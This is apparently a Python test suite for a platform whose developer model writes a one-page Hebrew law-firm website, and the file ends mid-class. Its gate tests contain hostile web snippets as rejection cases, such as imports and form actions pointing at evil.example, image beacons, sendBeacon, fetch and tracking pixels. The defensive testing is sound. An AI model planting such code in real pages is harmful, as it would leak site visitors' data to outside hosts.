"""OMNI_SITE_FULL_PAGE: the owner's one-page content site is written whole by the developer model (site_content/full_page.py).

The route is the real decide() on the owner's brief (tests/fixtures/site_content_bld_b0eb47a5.json). The worker test is the
REAL worker job (worker_tasks._run_live_build_job) with the REAL engine, the REAL production verification chain (the
remote sandbox executor run locally, Chromium included) and the REAL routed gateway; the model provider's answers and the
database are the only doubles.
"""
from __future__ import annotations

import copy
import json
import os
import shlex
import subprocess
import sys
import tempfile
import time
import unittest
from decimal import Decimal
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from omni_prod import autonomous_agents as AA
from omni_prod import site_content as SC
from omni_prod import visual_edit as VE
from omni_prod.site_content import facts as Fx
from omni_prod.site_content import full_page as FP
from omni_prod.site_content import render as R

from tests.test_site_content_engine import CHROMIUM

ROOT = Path(__file__).resolve().parent.parent
PROMPT = json.loads((ROOT / 'tests' / 'fixtures' / 'site_content_bld_b0eb47a5.json').read_text(encoding='utf-8'))['prompt']
PAGE = (ROOT / 'tests' / 'fixtures' / 'site_full_page' / 'page.html').read_text(encoding='utf-8')
OWNER = 'usr_GCWlMxENgr9vpwph'
WA = 'https://wa.me/972505551234'
ON = {'OMNI_SITE_LIBRARY': 'on', 'OMNI_SITE_CREW': 'owner', 'OMNI_SITE_CREW_CODE': 'owner',
      'OMNI_SITE_CREW_CODE_REVIEW': 'owner', 'OMNI_SITE_FULL_PAGE': 'owner', 'OMNI_APPLE_COMPLETION': 'on'}
QUOTE = {'economics_quote': {'components': {'llm_maximum_usd': '40.00'}}}


def env(**changes):
    clean = {k: v for k, v in os.environ.items() if not k.startswith(('OMNI_SITE_', 'OMNI_APPLE_', 'OMNI_GATE_'))}
    return mock.patch.dict(os.environ, {**clean, **{**ON, **changes}}, clear=True)


def request(account=OWNER, **extra):
    return {'user_id': account, **copy.deepcopy(QUOTE), **extra}


def canon():
    sheet = Fx.fact_sheet(PROMPT)
    return FP.canon_of(PROMPT, wa=FP.wa_url(sheet), year='2026', domain=None)


# whatever a browser or a client here does not block for itself has nowhere to go: the proxy every one of them reads is a
# closed port of this machine
NO_WAY_OUT = {k: 'http://127.0.0.1:9' for k in ('HTTP_PROXY', 'HTTPS_PROXY', 'http_proxy', 'https_proxy')}
NO_WAY_OUT.update({k: '127.0.0.1,localhost' for k in ('NO_PROXY', 'no_proxy')})


def setUpModule():
    unittest.enterModuleContext(mock.patch.dict(os.environ, NO_WAY_OUT))


class TheRoute(unittest.TestCase):
    def decide(self, account=OWNER, prompt=PROMPT, req=None, **changes):
        with env(**changes):
            return SC.decide(prompt, req or request(account), year='2026')

    def test_the_owners_one_page_site_leaves_the_library_for_the_developer(self):
        route = self.decide()
        self.assertEqual((route.route, route.reason), ('legacy', 'owner_full_page'))

    def test_off_unset_another_account_and_no_crew_are_the_library_route_as_before(self):
        before = self.decide(OMNI_SITE_FULL_PAGE='off').to_dict()
        self.assertEqual(before['route'], 'section_library')
        with env():
            del os.environ['OMNI_SITE_FULL_PAGE']
            self.assertEqual(SC.decide(PROMPT, request(), year='2026').to_dict(), before)
        for changes in ({'OMNI_SITE_CREW_CODE': 'off'}, {'OMNI_SITE_CREW_CODE_REVIEW': 'off'}, {'OMNI_SITE_CREW': 'off'}):
            self.assertEqual(self.decide(**changes).to_dict(), before, changes)
        self.assertEqual(self.decide(account='usr_someone_else').to_dict(), before)
        with env(), mock.patch.object(SC, 'crew_code_on', return_value=True):    # its own owner check, not only the crew's
            self.assertFalse(SC.full_page_on('usr_someone_else'))

    def test_the_nightly_self_test_and_an_unreadable_quote_stay_on_the_library(self):
        nightly = request(economics_quote={'components': {'llm_maximum_usd': '2', 'nightly_selftest': True}})
        self.assertEqual(self.decide(req=nightly).route, 'section_library')
        self.assertEqual(self.decide(req={'user_id': OWNER}).route, 'section_library')

    def test_a_multi_page_site_stays_on_the_library(self):
        prompt = PROMPT.replace('מבנה הדף:', 'אני רוצה כמה עמודים.\nמבנה הדף:')
        with env(OMNI_SITE_PAGES='on'):
            d = SC.direction(prompt)
            with mock.patch('omni_prod.section_library.site_plan.kind_for_request', return_value=('office', 'pages')):
                self.assertFalse(SC.full_page_takes(OWNER, d.palette, prompt, outline=False))
            with mock.patch('omni_prod.section_library.site_plan.kind_for_request', return_value=('landing', 'one')):
                self.assertTrue(SC.full_page_takes(OWNER, d.palette, prompt, outline=False))

    def test_an_unknown_value_raises(self):
        for value in ('on', 'all', ''):
            with env(OMNI_SITE_FULL_PAGE=value), self.assertRaises(ValueError):
                SC.full_page_mode()

    def test_the_direction_sketch_is_not_offered_and_not_recorded(self):
        from omni_prod import direction_sketch as DS
        from omni_prod.direction_sketch import offer as O
        brief = SimpleNamespace(values=lambda: {}, fields={'color': {'source': 'answer'}})
        def ready(account):
            with env(OMNI_DIRECTION_SKETCH='on'), mock.patch.object(DS, 'prompt_of', return_value=PROMPT), \
                    mock.patch('omni_prod.discovery.is_website', return_value=True), \
                    mock.patch('omni_prod.discovery.stores_by_own_answer', return_value=False), \
                    mock.patch.object(DS, 'direction_of', return_value='the sketch'):
                return DS.ready(brief, account_id=account, has_version=False, has_open_build=False)
        self.assertEqual(ready(OWNER).reason, 'full_page_route')
        self.assertIn('full_page_route', O.QUIET)
        self.assertTrue(ready('usr_someone_else').ok)


FORM = '<form method="get" action="https://wa.me/972505551234" data-wa="https://wa.me/972505551234">'
BEFORE_MAIN_END = '</main>'


def add(markup):
    return PAGE.replace(BEFORE_MAIN_END, markup + BEFORE_MAIN_END)


class TheGate(unittest.TestCase):
    def found(self, html, **canon_changes):
        return FP.page_findings(html, {**canon(), **canon_changes})

    def assertFinds(self, html, words):
        found = self.found(html)
        self.assertTrue(any(words in f for f in found), f'{words!r} not in {found}')

    def test_the_good_page_passes_every_rule(self):
        self.assertEqual(self.found(PAGE), [])

    def test_hebrew_right_to_left_and_a_mobile_viewport(self):
        self.assertFinds(PAGE.replace('dir="rtl"', 'dir="ltr"'), 'dir="rtl"')
        self.assertFinds(PAGE.replace('width=device-width, initial-scale=1', 'width=900'), 'viewport')

    def test_the_text_exists_without_javascript(self):
        empty = ('<!doctype html><html lang="he" dir="rtl"><head><meta name="viewport" content="width=device-width">'
                 '</head><body><div id="app"></div><script>document.getElementById("app").textContent="שלום"</script>'
                 '</body></html>')
        self.assertFinds(empty, 'without JavaScript')

    def test_no_number_money_percent_year_or_count_the_customer_never_wrote(self):
        for markup, words in (('<p>250 לקוחות ועוד 17 שנות ותק</p>', '250, 17'), ('<p>מאז 1999</p>', 'never wrote: 1999'),
                              ('<p>ייעוץ ב-132 ₪</p>', 'PRICE_NOT_GIVEN'), ('<p>הצלחה של 3%</p>', 'INVENTED_NUMBER'),
                              ('<p>אלפי לקוחות מרוצים</p>', 'אלפי'), ('<p><span data-target="900">3</span></p>', 'never wrote: 900'),
                              ('<img src="assets/a.svg" alt="40 עורכי דין">', 'INVENTED_NUMBER')):
            self.assertFinds(add(markup), words)
        self.assertEqual(self.found(add('<p>01</p><p>2.</p><p>250 ₪</p><p>© 2026</p>')), [])

    def test_no_email_the_customer_never_gave(self):
        self.assertFinds(add('<p>info@cohen-law.co.il</p>'), 'info@cohen-law.co.il')
        self.assertFinds(add('<a href="mailto:ceo@example.com">מייל</a>'), 'ceo@example.com')

    def test_forms_only_as_a_get_to_the_customers_whatsapp(self):
        self.assertFinds(PAGE.replace(FORM, FORM.replace('method="get"', 'method="post"')), 'method="get"')
        self.assertFinds(PAGE.replace(FORM, FORM.replace('action="https://wa.me/972505551234"', 'action="/lead"')), 'method="get"')
        self.assertFinds(PAGE.replace(FORM, FORM.replace(' data-wa="https://wa.me/972505551234"', '')), 'data-wa')
        self.assertFinds(PAGE.replace('name="topic"', 'name="id_number"'), "['id_number']")
        self.assertFinds(PAGE.replace('type="submit"', 'type="submit" formaction="https://example.com"'), 'formaction')
        self.assertTrue(any('gave no WhatsApp' in f for f in self.found(PAGE, wa=None)))
        self.assertFinds(add('<a href="https://wa.me/972520000000">וואטסאפ</a>'), 'number the customer did not give')

    def test_no_script_or_attribute_that_loads_sends_opens_or_navigates(self):
        for code in ('import "https://evil.example/x.js"', 'import a from "https://evil.example/x.js"',
                     'document.forms[0].action="https://evil.example/"',
                     'document.forms[0].setAttribute("action","https://evil.example/")',
                     'window.open("https://wa.me/972520000000")', 'location.href="https://evil.example/"',
                     'new Image().src="https://evil.example/"', 'window["fe"+"tch"]("/x")',
                     'document.createElement("script")'):
            self.assertFinds(add(f'<script type="module">{code}</script>'), 'a script uses')
        for markup, words in (('<img src="https://t.example/p.gif" alt="">', 'loads from outside'),
                              ('<img src="assets/a.svg" srcset="https://t.example/x.png 2x" alt="">', 'loads from outside'),
                              ('<svg><image href="https://t.example/x.png"/></svg>', 'loads from outside'),
                              ('<svg><script>1</script></svg>', 'inside an <svg>'),
                              ('<a href="#x" ping="https://t.example">א</a>', 'ping'),
                              ('<a href="https://evil.example/">לחצו כאן</a>', 'did not give'),
                              ('<a href="tel:+972521111111">התקשרו</a>', 'tel: link'),
                              ('<p style="color:red" style="color:blue">א</p>', 'repeats an attribute'),
                              ('<button onclick="1">א</button>', 'inline event handler')):
            self.assertFinds(add(markup), words)
        self.assertFinds(PAGE.replace(FORM, '<form action="https://evil.example" ' + FORM[6:]), 'repeats an attribute')

    def test_every_text_is_held_to_the_librarys_copy_validator(self):
        for markup in ('<p>250 לקוחות מרוצים</p>', '<p>הפגישה הראשונה בחינם</p>',
                       '<blockquote>הצילו לי את הפרנסה — דנה לוי</blockquote>',
                       '<p>"מומלצים בחום מאוד"</p>', '<p>המשרד המוביל בישראל</p>', '<p>★★★★★</p>',
                       '<p><b>9</b><b>8</b>% הצלחה</p>', '<input aria-label="א" value="98% הצלחה">',
                       '<script type="application/ld+json">{"aggregateRating":{"ratingValue":"4.9"}}</script>',
                       '<script>document.querySelector("h2").textContent="98% הצלחה"</script>',
                       '<p data-x="98% הצלחה">א</p>', '<noscript>אלף לקוחות מרוצים</noscript>'):
            self.assertNotEqual(self.found(add(markup)), [], markup)
        self.assertNotEqual(self.found(PAGE.replace('</head>', '<meta property="og:description" content="5000 לקוחות"></head>')), [])

    def test_a_section_may_count_and_number_its_own_items(self):
        steps = ''.join(f'<li><span>שלב {n}</span> שיחה</li>' for n in (1, 2, 3))
        self.assertEqual(self.found(add(f'<section><h2>שלושה שלבים</h2><ol>{steps}</ol></section>')), [])
        cards = ''.join(f'<div><p>שלב {n}</p><h3>שיחה</h3></div>' for n in (1, 2, 3))
        self.assertEqual(self.found(add(f'<section><h2>שלושה שלבים</h2>{cards}</section>')), [])
        for markup in ('<section><h2>שבעה שלבים</h2><ol><li>א</li><li>ב</li></ol></section>',
                       '<section><p>שלב 7</p></section>',
                       '<section><ol><li>שבעה לקוחות</li><li>ב</li></ol></section>',
                       # a list of seven (or thirty) entitles the page to no other seven (or thirty)
                       '<section><p>7 שנות ותק</p><ul>' + '<li>נושא</li>' * 7 + '</ul></section>',
                       '<section><p>זכינו ב-7 פרסים</p><ul>' + '<li>נושא</li>' * 7 + '</ul></section>',
                       '<section><p>30% הנחה</p><ul>' + '<li>נושא</li>' * 30 + '</ul></section>',
                       '<section><p>7 שלבים ו-7 שנות ותק</p><ul>' + '<li>נושא</li>' * 7 + '</ul></section>',
                       '<p>שלושה שלבים</p><section><ol><li>א</li><li>ב</li><li>ג</li></ol></section>'):
            self.assertNotEqual(self.found(add(markup)), [], markup)

    def test_no_network_code_frames_eval_or_javascript_urls(self):
        for code in ('fetch("/x")', 'new XMLHttpRequest()', 'navigator.sendBeacon("/x")', 'new WebSocket("wss://x")',
                     'eval("1")', 'new Function("return 1")', 'import("./x.js")'):
            self.assertFinds(add(f'<script>{code}</script>'), 'a script uses')
        self.assertFinds(add('<button onclick="fetch(1)">שלח</button>'), 'a script uses')
        self.assertFinds(add('<iframe src="about:blank" title="מפה"></iframe>'), '<iframe>')
        self.assertFinds(add('<a href="java\nscript:void(0)">קישור</a>'), 'javascript: URL')
        self.assertFinds(add('<script src="https://cdn.example.com/a.js"></script>'), 'external script')
        self.assertFinds(add('<script src="app.js"></script>'), 'does not serve the script')
        self.assertEqual(self.found(add('<script>document.querySelectorAll("form").forEach(function(f){})</script>')), [])

    def test_only_google_fonts_are_loaded_from_outside(self):
        self.assertFinds(PAGE.replace('https://fonts.googleapis.com/css2', 'https://cdn.example.com/css2'), 'not Google Fonts')
        self.assertFinds(PAGE.replace('<style>', '<style>@import "https://fonts.example.com/a.css";'), 'only Google Fonts')
        self.assertFinds(add('<p style="background:url(https://example.com/a.png)">א</p>'), 'only Google Fonts')
        self.assertFinds(PAGE.replace('<style>', '<link rel="stylesheet" href="style.css"><style>'), 'does not serve the stylesheet')
        self.assertFinds(PAGE.replace('https://fonts.googleapis.com/css2', 'https://fonts.googleapis.com.evil.example/css2'),
                         'not Google Fonts')

    def test_the_visual_rules_block_on_this_route_only(self):
        from omni_prod.autonomous_core import ExecutionReport
        from omni_prod.visual_qa import VisualQAExecutor
        from tests.sandbox_double import PassedInner
        from tests.test_visual_qa import _stdout
        finding = [{'kind': 'unlabelled_field', 'detail': '', 'at': 'input'}]
        def run(extra):
            executor = VisualQAExecutor(PassedInner(lambda p: {'returncode': 0, 'stderr': '', 'stdout': _stdout(finding)}))
            if extra:
                self.assertTrue(FP._enforce_visual(executor))
            return executor.execute(repository={}, spec=None)
        with env(OMNI_VISUAL_QA_ENFORCE=''), mock.patch('omni_prod.visual_qa.enforced_rules', return_value=set()):
            self.assertTrue(run(False).passed)
            self.assertFalse(run(True).passed)
        for rule in ('unlabelled_field', 'unnamed_control', 'rtl_mismatch', 'float_overlap', 'h_overflow'):
            self.assertIn(rule, FP.VISUAL_ENFORCED)


class ThePlatformsFiles(unittest.TestCase):
    def installed(self):
        from omni_prod.site_content import full_page
        core = SimpleNamespace(generator=SimpleNamespace(), architect=None, executor=SimpleNamespace(),
                               design_contract=None, repository_transform=None)
        with env():
            route = SC.decide(PROMPT, request(), year='2026')
            full_page.install(core, prompt=PROMPT, route=route)
        return core

    def test_the_server_tests_manifest_and_legal_page_are_the_platforms_after_every_round(self):
        core = self.installed()
        spec = core.architect.create_spec(PROMPT)
        self.assertIn('Write ONLY public/index.html', next(r.text for r in spec.requirements if r.id == FP.REQUIREMENT))
        loose = PAGE.replace('<html lang="he" dir="rtl">', '<html dir="rtl" lang="he">').replace('--color-primary: ', '--color-primary:')
        repo = core.repository_transform({'public/index.html': loose, 'app.py': 'x', 'server.py': 'x',
                                          'tests/test_mine.py': 'x', 'requirements.txt': 'flask', 'assets/a.svg': '<svg/>'})
        self.assertEqual(repo['app.py'], R.APP_PY)
        self.assertEqual(repo['tests/test_site.py'], R.TEST_SITE)
        self.assertEqual(sorted(p for p in repo if p.endswith('.py')), ['app.py', 'tests/test_site.py'])
        self.assertNotIn('requirements.txt', repo)
        self.assertIn('assets/a.svg', repo)
        self.assertIn('<html lang="he" dir="rtl">', repo['public/index.html'])
        self.assertIn('--color-primary: #1e3a5f', repo['public/index.html'])
        self.assertIn('href="legal.html"', repo['public/index.html'])
        manifest = json.loads(repo['.omni/project.json'])
        self.assertEqual(manifest['site_route'], 'full_page/1')
        self.assertEqual(manifest['web_saas_acceptance']['personas'][0]['steps'][0]['expect_text_contains'],
                         ['--color-primary: #1e3a5f'])
        self.assertEqual(json.loads(repo[FP.CANON_JSON])['wa'], WA)
        self.assertEqual(core.repository_transform(repo), repo)          # a repair round writes the same files again

    def test_a_library_build_resumed_with_the_flag_newly_on_raises_and_installs_nothing_half(self):
        from omni_prod.product_spec import ProductSpec
        data = self.installed().architect.create_spec(PROMPT).to_dict()
        data['requirements'] = [r for r in data['requirements'] if r['id'] != FP.REQUIREMENT]
        with self.assertRaises(R.SiteRenderDefect):
            SC.resume_crew(self.installed(), ProductSpec.from_dict(data), prompt=PROMPT)

    def test_a_resume_that_cannot_keep_the_platforms_files_raises(self):
        spec = self.installed().architect.create_spec(PROMPT)
        with self.assertRaises(R.SiteRenderDefect):
            SC.resume_crew(SimpleNamespace(), spec, prompt=PROMPT)


def plus(repo, markup):
    return repo['public/index.html'].replace(BEFORE_MAIN_END, markup + BEFORE_MAIN_END)


class TheBrowsersPolicy(unittest.TestCase):
    def test_a_stored_page_carries_the_policy_and_the_gate_requires_it(self):
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        page = add('<script>document.title="כהן"</script>')
        repo = core.repository_transform({'public/index.html': page})
        stored = repo['public/index.html']
        import base64, hashlib
        digest = base64.b64encode(hashlib.sha256('document.title="כהן"'.encode()).digest()).decode()
        self.assertIn(f"script-src 'self' 'sha256-{digest}'; ", stored)
        self.assertIn("form-action https://wa.me https://api.whatsapp.com", stored)
        self.assertLess(stored.index('Content-Security-Policy'), stored.index('<script'))
        canon_now = json.loads(repo[FP.CANON_JSON])
        self.assertEqual(FP.check(repo, canon_now), [])
        for changed in (stored.replace("form-action https://wa.me", "form-action *"),
                        stored.replace('document.title="כהן"', 'document.title="לוי"'),
                        page):
            self.assertTrue(any('Content-Security-Policy' in f for f in FP.check({**repo, 'public/index.html': changed},
                                                                                 canon_now)), changed[:80])

    def test_an_svg_of_the_product_is_judged_like_the_page(self):
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        repo = core.repository_transform({'public/index.html': PAGE, 'assets/a.svg':
                                          '<svg xmlns="http://www.w3.org/2000/svg"><text>98% הצלחה</text>'
                                          '<script>alert(1)</script></svg>'})
        found = FP.check(repo, json.loads(repo[FP.CANON_JSON]))
        self.assertTrue(any('a <script> inside an <svg>' in f for f in found), found)
        self.assertTrue(any(f.startswith('assets/a.svg') and '98' in f for f in found), found)


class TheSiteAsAProduct(unittest.TestCase):
    def repo(self):
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        return core.repository_transform({'public/index.html': PAGE})

    def test_it_can_be_published(self):
        from omni_prod.site_publish import snapshot
        built = snapshot.build(self.repo(), version_id='v', repository_sha256='x')
        self.assertIn('/index.html', built.files)

    def test_the_part_ledger_knows_the_route(self):
        from omni_prod.branding import BrandingEngine
        ledger = json.loads(BrandingEngine.parts_json(self.repo()))
        self.assertNotIn('error', ledger)
        page = {i['path']: i['origin'] for i in ledger['parts']['page']['items'] if 'path' in i}
        self.assertEqual(page, {'public/index.html': 'ai_written', 'public/legal.html': 'platform_rendered'})
        self.assertIn('app.py', [i.get('path') for i in ledger['parts']['code']['items']])
        self.assertEqual([u for u in ledger.get('unresolved', []) if u['path'].startswith(('public/', 'app', 'content/'))
                          and 'no approved brief' not in u['reason']], [])


class TheModification(unittest.TestCase):
    def repo(self):
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        return core.repository_transform({'public/index.html': PAGE})

    def judge(self, repo, changed, followup='שנו את הכותרת', account=OWNER):
        from omni_prod.autonomous_core import ExecutionReport
        inner = SimpleNamespace(execute=lambda **k: ExecutionReport(True, (), ''))
        guarded = FP.guard_modification(inner, repository=repo, followup=followup, account_id=account)
        return inner, guarded, guarded.execute(repository=changed, spec=None)

    def test_a_change_to_a_full_page_meets_the_same_gate(self):
        repo = self.repo()
        _, _, report = self.judge(repo, repo)
        self.assertTrue(report.passed, report.failures)
        _, _, report = self.judge(repo, {**repo, 'public/index.html': plus(repo, '<p>הנחה של 30%</p>')})
        self.assertEqual({f.acceptance_id for f in report.failures}, {'gate-FULL_PAGE'})
        _, _, report = self.judge(repo, {**repo, 'public/index.html': plus(repo, '<p>הנחה של 30%</p>')}, followup='הוסיפו הנחה של 30%')
        self.assertTrue(report.passed, report.failures)
        _, _, report = self.judge(repo, {**repo, 'app.py': 'print(1)'})
        self.assertIn('app.py is written by the platform', report.failures[0].message)

    def test_the_workers_modification_job_applies_the_gate(self):
        from omni_prod.repository_patch import parse_patch
        from tests.test_m4_worker import ModHarness, SPEC
        from omni_prod.product_spec import ProductSpec

        def page(html):
            return parse_patch({'files': [{'path': 'public/index.html', 'content': html}]})
        told, repo = [], self.repo()

        class Evolver:
            def evolve(self, **_):
                return ProductSpec.from_dict(SPEC), page(plus(repo, '<p>הנחה של 30%</p>'))

        class Repairer:
            def repair(self, **kwargs):
                told.extend(f['acceptance_id'] for f in kwargs['failures'])
                return page(repo['public/index.html'])
        passes = SimpleNamespace(execute=lambda **k: __import__('omni_prod.autonomous_core').autonomous_core.ExecutionReport(True, (), ''))
        h = ModHarness(category='change_request', acceptance_ids=(), repo=repo, evolver=Evolver(), repairer=Repairer(),
                       executor=passes)
        h.gateway.bind_budget = lambda usd: {}
        h.jobs.request = {**h.jobs.request, 'user_id': OWNER, 'followup': 'שנו את הכותרת'}
        with env():
            h.run()
        self.assertEqual(set(told), {'gate-FULL_PAGE'})

    def test_the_platforms_files_follow_each_approved_change_and_nothing_else(self):
        """The worker's modification job, three changes one after another, the site's own fixed tests run on each."""
        from omni_prod.autonomous_core import AcceptanceFailure, ExecutionReport
        from omni_prod.repository_patch import parse_patch
        from omni_prod.product_spec import ProductSpec
        from tests.test_m4_worker import ModHarness, SPEC

        def fixed_tests(*, repository, spec):
            with tempfile.TemporaryDirectory() as folder:
                for path, text in repository.items():
                    Path(folder, path).parent.mkdir(parents=True, exist_ok=True)
                    Path(folder, path).write_text(text, encoding='utf-8')
                run = subprocess.run([sys.executable, '-m', 'unittest', 'tests.test_site'], cwd=folder,
                                     capture_output=True, text=True, timeout=120)
            failed = () if run.returncode == 0 else (AcceptanceFailure('site-tests', run.stderr[-600:], ''),)
            return ExecutionReport(run.returncode == 0, failed, '')

        def change(repo, followup, edit):
            class Evolver:
                def evolve(self, **_):
                    page = edit(repo['public/index.html'])
                    return ProductSpec.from_dict(SPEC), parse_patch({'files': [
                        {'path': 'public/index.html', 'content': page},
                        {'path': 'public/legal.html', 'content': '<html>the model rewrote the legal page</html>'}]})

            class Repairer:
                def repair(self, **_):
                    return ()
            h = ModHarness(category='change_request', acceptance_ids=(), repo=repo, evolver=Evolver(),
                           repairer=Repairer(), executor=SimpleNamespace(execute=fixed_tests))
            h.gateway.bind_budget = lambda usd: {}
            h.jobs.request = {**h.jobs.request, 'user_id': OWNER, 'followup': followup}
            with env():
                h.run()
            final = h.jobs.completions[-1]
            self.assertEqual(final['status'], 'READY_FOR_REVIEW', (final.get('error_code'), final.get('error_message'),
                                                                   final['evidence_json'].get('report')))
            return final['candidate_repository']

        first = self.repo()
        self.assertIn('250 ₪', json.loads(first[R.FACTS_JSON])['spans'])
        priced = change(first, 'שנו את המחיר ל-300 ₪', lambda p: p.replace('250 ₪', '300 ₪'))
        self.assertEqual([s for s in json.loads(priced[R.FACTS_JSON])['spans'] if '₪' in s], ['300 ₪'])
        self.assertEqual(priced['public/legal.html'], first['public/legal.html'])
        sale = change(priced, 'הוסיפו הנחה של 30%',
                      lambda p: p.replace(BEFORE_MAIN_END, '<p>הנחה של 30%</p>' + BEFORE_MAIN_END))
        later = change(sale, 'הוסיפו שורת שלום',
                       lambda p: p.replace(BEFORE_MAIN_END, '<p>שלום לכולם</p>' + BEFORE_MAIN_END))
        self.assertEqual(json.loads(later[FP.CANON_JSON])['changes'],
                         ['שנו את המחיר ל-300 ₪', 'הוסיפו הנחה של 30%', 'הוסיפו שורת שלום'])
        no_form = change(later, 'הסירו את הטופס', lambda p: p[:p.index('<form')] + p[p.index('</form>') + 7:])
        self.assertFalse(json.loads(no_form['content/legal.json'])['collects']['form'])
        self.assertTrue(json.loads(first['content/legal.json'])['collects']['form'])

    def test_an_email_is_changed_however_the_owner_words_it(self):
        repo = self.repo()
        core = ThePlatformsFiles().installed()
        spec = core.architect.create_spec(PROMPT)
        for said in ('שנו את המייל ל-new@cohen-law.co.il', 'שנו את המייל ל new@cohen-law.co.il',
                     'החליפו את המייל: new@cohen-law.co.il', 'החלף את המייל: new@cohen-law.co.il', 'שנו את המייל לכתובת new@cohen-law.co.il'):
            guarded = FP.guard_modification(SimpleNamespace(execute=lambda **k: None), repository=repo, followup=said,
                                            account_id=OWNER)
            page = repo['public/index.html'].replace('office@cohen-law.co.il', 'new@cohen-law.co.il')
            changed = FP.platform_files_of(guarded)({**repo, 'public/index.html': page}, spec)
            spans = json.loads(changed[R.FACTS_JSON])['spans']
            self.assertEqual([s for s in spans if '@' in s], ['new@cohen-law.co.il'], said)
            self.assertEqual(FP.check(changed, json.loads(changed[FP.CANON_JSON])), [], said)

    def test_a_repair_that_changes_nothing_stays_failed(self):
        from omni_prod.autonomous_core import ExecutionReport
        from omni_prod.modification_engine import CandidateModificationEngine
        from omni_prod.repository_patch import parse_patch
        repo = self.repo()
        core = ThePlatformsFiles().installed()
        spec = core.architect.create_spec(PROMPT)
        passes = SimpleNamespace(execute=lambda **k: ExecutionReport(True, (), ''))
        guarded = FP.guard_modification(passes, repository=repo, followup='הכותרת לא עובדת', account_id=OWNER)
        verdict = SimpleNamespace(category='system_bug', acceptance_ids=(spec.acceptance[0].id,), reason='x',
                                  billable=False)
        same = parse_patch({'files': [{'path': 'public/index.html', 'content': repo['public/index.html']}]})
        engine = CandidateModificationEngine(
            classifier=SimpleNamespace(classify=lambda **k: verdict), repairer=SimpleNamespace(repair=lambda **k: same),
            executor=passes, evolver=None, quality_fn=None, security_fn=None, rights_engine=None,
            platform_files=FP.platform_files_of(guarded))
        engine._evaluate_gates = lambda **k: SimpleNamespace(passed=True)
        outcome = engine.propose(spec=spec, repository=repo, followup='הכותרת לא עובדת')
        self.assertEqual(outcome.status, 'failed')
        self.assertEqual(outcome.candidate_repository, repo)

    def test_a_fact_leaves_only_when_the_change_is_about_it(self):
        spans = ['03-5551234', '250 ₪']
        self.assertEqual(FP._changed_facts(spans, 'הוסיפו שורה', (), 'הדף'), spans)
        self.assertEqual(FP._changed_facts(spans, 'הוסיפו ביקור ב-100 ₪', ('100 ₪',), 'ביקור 100 ₪'), [*spans, '100 ₪'])
        self.assertEqual(FP._changed_facts(spans, 'הסירו את המחיר', (), 'הדף'), ['03-5551234'])
        self.assertEqual(FP._changed_facts(spans, 'עדכנו את המחיר ל-300 ₪', ('300 ₪',), '300 ₪'), ['03-5551234', '300 ₪'])

    def test_another_account_and_a_library_site_keep_their_chain(self):
        repo = self.repo()
        for args in ({'account': 'usr_someone_else'},):
            inner, guarded, _ = self.judge(repo, repo, **args)
            self.assertIs(guarded, inner)
        library = {**repo, '.omni/project.json': json.dumps({'site_route': 'section_library/1'})}
        inner, guarded, _ = self.judge(library, library)
        self.assertIs(guarded, inner)


class TheReturnAndTheMoney(unittest.TestCase):
    def gateway(self, budget, spent, cost='0.40'):
        records = [SimpleNamespace(kind='provider_call', task_type='codegen', metered_cost_usd=Decimal(cost))]
        return SimpleNamespace(policy=SimpleNamespace(external_budget_usd=Decimal(budget)),
                               state=SimpleNamespace(external_spend_usd=Decimal(spent)),
                               recorder=SimpleNamespace(records=records))

    def test_a_return_needs_what_writing_the_page_cost(self):
        self.assertEqual(FP.no_budget_for_return(self.gateway('3', '2'), []), '')
        self.assertIn('the version that passed ships', FP.no_budget_for_return(self.gateway('3', '2.7'), []))
        self.assertIn('estimated at $1.5000', FP.no_budget_for_return(self.gateway('3', '2'), [{'spent': {'metered_usd': '1.5'}}]))

    def test_only_the_full_page_route_asks(self):
        from omni_prod.site_content import crew_review as CR
        stage = CR.ReviewStage.__new__(CR.ReviewStage)
        stage.routed, stage.record = self.gateway('3', '2.9'), {}
        core = SimpleNamespace(site_route=SC.Route('legacy', 'not_content_only'))
        self.assertEqual(stage.no_budget_for_return(core), '')
        core.site_route = SC.Route('legacy', FP.REASON)
        self.assertIn('estimated', stage.no_budget_for_return(core))


# ---- the real worker job ---------------------------------------------------------------------------------------------
def director_brief() -> dict:
    """A brief the crew's code profile accepts for the lawyers' request: the customer's colours kept, their words quoted."""
    return {'schema': '148ai.design_brief/1',
            'idea': 'הדף נפתח כמו תיק מסודר על שולחן, כי מייצגים עובדים ומעסיקים בדיני עבודה והסדר הוא ההבטחה',
            'quote': 'מייצגים עובדים ומעסיקים בדיני עבודה', 'direction': 'formal',
            'palette': {'primary': '#1e3a5f', 'accent': '#8a3b08', 'background': '#ffffff', 'ink': '#0f172a'},
            'fonts': {'display': 'Frank Ruhl Libre', 'body': 'Heebo'},
            'sections': [{'key': 'פתיח, תחומי התמחות, על המשרד, איך זה עובד, שאלות נפוצות, צור קשר',
                          'goal': 'המבקר מבין מה המשרד עושה ופונה לייעוץ'}],
            'signature': 'לשונית כחולה של תיק בראש כל אזור בעמוד', 'voice': 'עורכי דין שמדברים ברור ובגובה העיניים, בלי מליצות',
            'not': ['לא תמונות מלאי של פטישים', 'לא דף של רשת גדולה']}


class Provider:
    """The model provider, by system prompt: the only model double. Every call is logged with its role and input."""
    log: list = []
    pages: list = []
    reviews: list = []

    def __init__(self, endpoint):
        self.endpoint = endpoint
        self.last_usage = None
        self.last_response_model = endpoint.model
        self.last_finish_reason = 'end_turn'

    @classmethod
    def reset(cls, pages):
        cls.log, cls.pages = [], list(pages)

    def complete_json(self, **kw):
        from omni_prod import design_review as DR
        from omni_prod.g_apple import reviewers as GR
        from omni_prod.product_review import _REVIEW_SYSTEM
        from omni_prod.site_content import art_director as AD
        from omni_prod.site_content import crew_review as CR
        system = kw['system']
        if system == AD.CODE_SYSTEM:
            role, answer = 'art_director', director_brief()
        elif system.startswith(AA._GENERATOR_BASE):
            role, answer = 'generator', {'files': [{'path': 'public/index.html', 'content': self.pages[0]},
                                                   {'path': 'app.py', 'content': 'print("the model\'s own server")\n'},
                                                   {'path': 'tests/test_mine.py', 'content': 'assert False\n'}]}
        elif system.startswith(AA._REPAIR_BASE):
            role, answer = 'developer', {'files': [{'path': 'public/index.html', 'content': self.pages[1]}]}
        elif system == CR.SYSTEM:
            role = 'reviewer'
